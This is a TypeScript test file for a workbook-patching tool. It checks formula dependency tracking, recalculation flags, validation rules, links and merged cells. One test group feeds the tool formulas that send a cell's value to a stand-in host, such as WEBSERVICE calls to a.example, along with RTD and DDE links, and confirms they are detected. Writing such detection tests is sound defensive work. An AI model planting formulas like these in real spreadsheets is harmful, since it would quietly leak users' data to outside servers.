import assert from 'node:assert/strict';
import { test } from 'node:test';
import { type Patched, patchWorkbook } from '../../src/documents/patch/workbook.ts';
import { type Content, bookParts, oneSheet } from '../fixtures/workbooks/book.ts';
import { type Part, writeZip } from '../fixtures/workbooks/zip.ts';

const set = (bytes: Buffer, ref = 'A1'): Patched =>
  patchWorkbook(bytes, [{ sheet: 'Data', ref, value: { n: '6' } }], { formulasAsText: false });
const emptied = (made: Patched): string[] => made.derived.map((d) => d.ref).sort();
const hasFlag = (made: Patched): boolean => made.manifest.some((m) => m.kind === 'calc_flag');
/** 5 in A1, 3 in B1, and formulas from C1 on. */
const book = (formulas: readonly (string | Content)[], names?: string, after?: string): Buffer =>
  oneSheet([[5, 3, ...formulas.map((f) => (typeof f === 'string' ? { f, v: 1 } : f))]], {
    ...(names === undefined ? {} : { book: { names } }),
    ...(after === undefined ? {} : { after }),
  });

test('reads.unknown: a function that is not known counts as one that hangs on every cell', () => {
  for (const f of [
    'EVALUATE("A"&1)',
    '_xll.PRICE("x")',
    '_xludf.NEW(1)',
    'GET.CELL(5)',
    'Own_Fn()',
    'CELL("contents")',
  ])
    assert.deepEqual(emptied(set(book([f, 'C1+1', '1+1']))), ['C1', 'D1'], f);
});
test('reads.unknown: a known one hangs on what it names and on nothing else', () => {
  const known = [
    '_xlfn.XLOOKUP(B1,B1,B1)',
    '_xlfn._xlws.FILTER(B1:B1,TRUE)',
    'ROUND(B1,2)',
    '_xlfn.LET(_xlpm.x,B1,_xlpm.x*2)',
  ];
  assert.deepEqual(emptied(set(book(known))), []);
  assert.deepEqual(emptied(set(book(known), 'B1')), ['C1', 'D1', 'E1', 'F1']);
});
test('reads.shape: the third range of a shared SUMIF takes the shape that the first one has in that cell', () => {
  for (const name of ['SUMIF', 'AVERAGEIF']) {
    const shared = 't="shared" si="0"';
    const running = oneSheet([
      ['x', 10, { f: `${name}(A$1:A1,"x",B$1)`, v: 10, fa: `${shared} ref="C1:C3"` }],
      ['x', 20, { f: '', v: 30, fa: shared }],
      ['x', 5, { f: '', v: 35, fa: shared }],
    ]);
    assert.deepEqual(emptied(set(running, 'B2')), ['C2', 'C3'], name);
    assert.deepEqual(emptied(set(running, 'B3')), ['C3'], name);
  }
});
test('reads.lambda: a function that the workbook has by name reads what its text names', () => {
  const names =
    '<definedName name="TWICE">_xlfn.LAMBDA(_xlpm.x,_xlpm.x*Data!$A$1)</definedName><definedName name="HALF">_xlfn.LAMBDA(_xlpm.x,_xlpm.x/2)</definedName><definedName name="AGAIN">_xlfn.LAMBDA(_xlpm.x,TWICE(_xlpm.x))</definedName>';
  assert.deepEqual(emptied(set(book(['TWICE(2)', 'HALF(2)', 'AGAIN(2)', 'HALF(A1)'], names))), [
    'C1',
    'E1',
    'F1',
  ]);
});
test('reads.flag: whatever hangs on the cell asks for a full calculation, also one without a stored value', () => {
  assert.equal(hasFlag(set(book([{ f: 'A1*2' }]))), true);
  assert.equal(hasFlag(set(book(['B1*2']))), false);
});

test('sends: a formula that would hand the new value to the outside is named', () => {
  const names =
    '<definedName name="ASK">_xlfn.LAMBDA(_xlpm.x,_xlfn.WEBSERVICE("https://a.example/"&amp;_xlpm.x))</definedName>';
  const made = set(
    book(
      [
        '_xlfn.WEBSERVICE("https://a.example/"&A1)',
        '_xlfn.IMAGE("https://a.example/"&B1)',
        'RTD("x",,C1)',
        'ASK(A1)',
        '"WEBSERVICE("&A1',
      ],
      names,
    ),
  );
  assert.deepEqual(made.sends, ['Data!C1 (WEBSERVICE)', 'Data!E1 (RTD)', 'Data!F1 (WEBSERVICE)']);
  assert.deepEqual(set(book(['A1*2'])).sends, []);
});
test('sends: a link to a running program is one, and a link to a file is none', () => {
  const linked = (inner: string): Buffer => {
    const parts = bookParts({
      sheets: [{ name: 'Data', rows: [[5, 3, { f: "A1*'[1]Sheet'!B1", v: 1 }, { f: 'A1*[1]!Rate', v: 1 }]] }],
    });
    return writeZip([
      ...parts.map(([name, text]): Part => [
        name,
        name === 'xl/workbook.xml'
          ? String(text).replace(
              '</sheets>',
              '</sheets><externalReferences><externalReference r:id="x1"/></externalReferences>',
            )
          : name === 'xl/_rels/workbook.xml.rels'
            ? String(text).replace(
                '</Relationships>',
                '<Relationship Id="x1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLink" Target="externalLinks/externalLink1.xml"/></Relationships>',
              )
            : text,
      ]),
      [
        'xl/externalLinks/externalLink1.xml',
        `<externalLink xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">${inner}</externalLink>`,
      ],
    ]);
  };
  assert.deepEqual(set(linked('<ddeLink ddeService="desk" ddeTopic="prices"/>')).sends, [
    'Data!C1 (a link to another program)',
    'Data!D1 (a link to another program)',
  ]);
  assert.deepEqual(set(linked('<externalBook/>')).sends, []);
});

test('beside: a rule for a cell and a link on it stay, and are named', () => {
  const after =
    '<dataValidations><dataValidation type="whole" sqref="B9 A1:A3"><formula1>1</formula1></dataValidation></dataValidations><hyperlinks><hyperlink ref="A1" location="Data!B1"/></hyperlinks>';
  const newer =
    '<extLst><ext><x14:dataValidations><x14:dataValidation type="list"><x14:formula1><xm:f>Data!B1</xm:f></x14:formula1><xm:sqref>A1</xm:sqref></x14:dataValidation></x14:dataValidations></ext></extLst>';
  assert.match(
    set(book([], undefined, after)).notes.join(' | '),
    /Data!A1 has a rule .* \| Data!A1 is a link/,
  );
  assert.deepEqual(set(book([], undefined, after), 'B1').notes, []);
  assert.match(set(book([], undefined, newer)).notes.join(), /Data!A1 has a rule/);
  assert.deepEqual(set(book([], undefined, newer), 'B1').notes, []);
});
test('merged: a range in single quotes is seen too', () => {
  for (const ref of ['ref="A1:B1"', "ref='A1:B1'", 'x="1" ref = "A1:B1"'])
    assert.throws(
      () => set(book([], undefined, `<mergeCells><mergeCell ${ref}/></mergeCells>`), 'B1'),
      /merged cells A1:B1/,
    );
});
